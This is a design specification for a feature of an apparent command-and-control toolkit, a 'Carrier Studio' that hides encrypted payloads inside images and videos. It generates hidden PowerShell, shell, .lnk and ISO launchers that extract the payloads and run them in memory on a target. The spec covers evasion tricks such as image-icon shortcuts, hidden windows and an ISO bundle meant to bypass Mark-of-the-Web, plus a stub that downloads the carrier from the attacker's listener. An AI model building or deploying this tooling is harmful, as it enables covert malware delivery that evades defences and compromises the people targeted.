# Package 10 — Carrier Studio (Image / Video Payload Hiding)

**Goal:** upload an image or video in the dashboard, embed a payload inside it,
download the carrier + a matching extractor/launcher, and have the payload run
on the target. Every step from the UI, inside the Docker container.

Depends on: Packages 1–2 (listener + payload builder), 11 (Docker isolation).

---

## 1. Is it possible? — yes, at four levels

| Mode | Technique | Capacity | Survives | Effort |
|---|---|---|---|---|
| `trailer` | Append encrypted payload after PNG `IEND` / JPEG `EOI` / MP4 last box (or after a ZIP's central directory). File still opens. | Unlimited | Copying, file upload as document. Dies on media recompression. | Low |
| `metadata` | PNG `tEXt/zTXt/iTXt`, JPEG `COM`/EXIF `UserComment`, MP4 `udta`/`uuid`/`free` boxes, H.264 SEI `user_data_unregistered`. | KB–MB | Opens normally; visible to `exiftool`/`strings` (encrypt). | Low–med |
| `lsb` | Pixel LSB (PNG/BMP) / PCM audio LSB; optional DCT / motion-vector for video. | ~5–15% of carrier | Casual inspection. Dies on recompression/transcode. | Med |
| `polyglot` | Image + ZIP (valid both); SVG with script; HTML smuggling; PE with image overlay. | Unlimited | Opens in both parsers. | Med |

**Reality check:** a `.jpg` does not execute on double-click. Real delivery is
a **carrier + launcher** pair:
- Windows launcher: `.lnk` / `.hta` / `.ps1` / `.cmd` / `.iso` bundle that
  extracts the trailer and runs it in memory (PowerShell
  `[Reflection.Assembly]::Load` or temp exe), or a script that downloads the
  carrier from the listener (`/carrier/{payload_id}`).
- macOS/Linux: `.command` / `.sh` / `.desktop`.
- A true "photo that runs by itself" needs a parser bug or a file-association
  trick — treat as optional P2 (e.g. `.lnk` with image icon, double extension).

**2026 real-world evidence:** the `buildrunner-dev` npm package (Feb 2026) hid
a 4,903-byte AMSI-bypass PowerShell script in a 41×41 PNG and a 136 KB .NET
loader in a 141×141 PNG (RGB pixel encoding), served a third stego PNG as live
C2 (Pulsar RAT), used `fodhelper.exe` UAC bypass, hidden `conhost.exe`
PowerShell, process hollowing, and Startup-folder persistence. Image hosts
(ImgBB) were the transport.

---

## 2. Backend: `carrier/` package (new)

```
carrier/
  __init__.py
  embed.py       # embed(payload: bytes, carrier: Path, mode, passphrase) -> Path
  extract.py     # extract(carrier: Path, mode, passphrase) -> bytes
  metadata.py    # EXIF / PNG chunks / MP4 box readers+writers
  lsb.py         # pixel LSB embed/extract (PNG/BMP), optional video frames
  launcher.py    # generate .ps1/.sh/.lnk/.hta/.iso/.desktop extractor
  registry.py    # manifest table (carriers) + artifact paths
```

### `carrier/embed.py`

```python
def embed(
    carrier_path: str,
    payload_bytes: bytes,
    mode: str,                 # trailer | metadata | lsb | polyglot
    passphrase: str = "",
    *,
    split: int = 1,            # split payload across N carriers (future)
) -> dict:                     # {"output_path", "carrier_sha256", "payload_sha256", "capacity_used"}
```

- Encrypt payload first: AES-256-GCM, key = PBKDF2(passphrase, salt) (salt
  stored in a small header), header = magic `AKLC1` + version + mode + salt +
  nonce + length. Same format for every mode.
- `trailer`: append header+payload to the carrier bytes. For MP4, append after
  the last top-level box; for JPEG after `FFD9`; for PNG after `IEND` chunk.
- `metadata`: write the encrypted blob into the mode's slot (PNG `tEXt` key
  `Comment`; JPEG `COM` segment / EXIF `UserComment`; MP4 `uuid` box). Respect
  size limits; report if it doesn't fit.
- `lsb`: PNG/BMP RGB LSBs, spread sequentially with a per-image seed; capacity
  check; report `capacity_used`.
- `polyglot`: build image+ZIP (valid both) by appending a stored ZIP and
  fixing the ZIP prefix (or simply use trailer — a JPEG+ZIP is already a
  polyglot).

### `carrier/extract.py`

- `extract(carrier_path, mode="auto", passphrase="") -> bytes` — mode `auto`
  detects `AKLC1` trailer, metadata slot, or LSB header.
- Used for the **verify** button (extract → sha256 compare → show payload
  preview).

### `carrier/launcher.py`

Generate a launcher next to the carrier:
- `launcher.ps1` (Windows): reads bytes after the image trailer (or reads a
  local file), AES-GCM decrypts (passphrase embedded or prompted), loads the
  .NET assembly in memory or writes to `%TEMP%` and starts it; optional
  `-WindowStyle Hidden`.
- `launcher.sh` / `.command` (macOS/Linux): same via `python3` / `dd` / temp
  file.
- `launcher.lnk` (Windows): points to `powershell.exe -NoP -W Hidden -File ...`
  with the carrier image as icon (generated via a small PowerShell script or
  Python `pylnk3`-free writer; if too complex, emit a `.ps1` + `.cmd` pair
  first, `.lnk` in P2).
- `bundle.iso` (optional, P2): ISO containing `carrier.jpg` + `.lnk` to
  bypass Mark-of-the-Web (T1553.005).
- Stub variant: launcher downloads `GET <listener>/carrier/{payload_id}` and
  extracts from that.

### Storage

New table `carriers` in `data/fleet.db` (or `payloads` table extension):

```sql
CREATE TABLE IF NOT EXISTS carriers (
  id TEXT PRIMARY KEY,
  payload_id TEXT DEFAULT '',
  name TEXT NOT NULL,
  mode TEXT NOT NULL,            -- trailer | metadata | lsb | polyglot
  carrier_type TEXT NOT NULL,    -- image | video
  original_name TEXT,
  carrier_path TEXT NOT NULL,    -- /data/carriers/<id>/carrier.<ext>
  launcher_path TEXT DEFAULT '',
  carrier_sha256 TEXT NOT NULL,
  payload_sha256 TEXT NOT NULL,
  payload_size INTEGER NOT NULL,
  capacity_used REAL DEFAULT 0,
  created_at REAL NOT NULL
);
```

Artifacts under `/data/carriers/<id>/` (Docker volume, never host).

---

## 3. Dashboard API — `dashboard/routes/carrier_api.py` (new)

Prefix `/api/dashboard/carriers`, auth `get_current_user_api`, CSRF on
POST/DELETE.

```
POST   /embed      multipart: carrier (file), payload_file (file) OR payload_id,
                   mode, passphrase, launcher (ps1|sh|cmd|lnk|none)
                   → {carrier_id, output_name, verify: {ok, sha256}, capacity}
GET    /           list carriers (manifest)
GET    /{id}       detail
GET    /{id}/download/carrier
GET    /{id}/download/launcher
POST   /{id}/verify   {passphrase} → {ok, payload_sha256, preview}
DELETE /{id}
```

- Payload source: uploaded file (binary, config.yaml, script, harvest bundle)
  **or** pick an existing payload from the Payload Builder manifest.
- Listener: `GET /carrier/{payload_id}` in `server/app.py` serves the carrier
  for the stub launcher.
- Capacity check before embed; reject with a clear error if too big for
  `metadata`/`lsb`; suggest `trailer` or video.

---

## 4. Frontend — `/carrier` page

`dashboard/templates/carrier.html` + `dashboard/static/js/carrier.js`,
nav item in `base.html` + command palette, page route in `pages.py`.

Sections:
1. **Carrier** — drag/drop image/video; shows type, dimensions, size, and
   capacity per mode.
2. **Payload** — upload file or select a built payload (dropdown from
   `/api/dashboard/payloads`); optional passphrase.
3. **Mode** — radio: trailer / metadata / lsb / polyglot, with a compatibility
   warning ("send as file — messaging apps recompress and strip metadata").
4. **Launcher** — choose ps1 / sh / cmd / lnk / none; auto-included in
   download.
5. **Embed & Verify** — POST, show verify result (extracted hash matches),
   download buttons for carrier + launcher, copy stub URL.
6. **History** — table of carriers: name, mode, size, payload, created,
   download, delete.

---

## 5. Acceptance

- Upload a 1 MB JPEG + a 200 KB binary, mode `trailer` → output opens as an
  image, `extract` returns the exact bytes (sha256 match), launcher extracts
  and runs it.
- `metadata` mode: `exiftool` shows the carrier still valid; payload fits or
  clear error.
- `lsb`: PNG round-trip returns exact bytes; capacity reported.
- Carrier with payload > carrier size works in `trailer`, fails cleanly in `lsb`.
- History persists across container restart (Docker volume).
- No file written outside `/data` in the container.
- Tests: `tests/test_carrier.py` — round-trip for every mode, encryption
  wrong-passphrase fails, capacity boundaries, launcher generation contains the
  right commands, API list/verify.

## Out of scope (P2)

Deep-learning stego (HiDDeN/StegaStamp), DCT/motion-vector video stego,
survive-recompression robust embedding, `.lnk` binary writer, ISO bundling,
multi-carrier split.
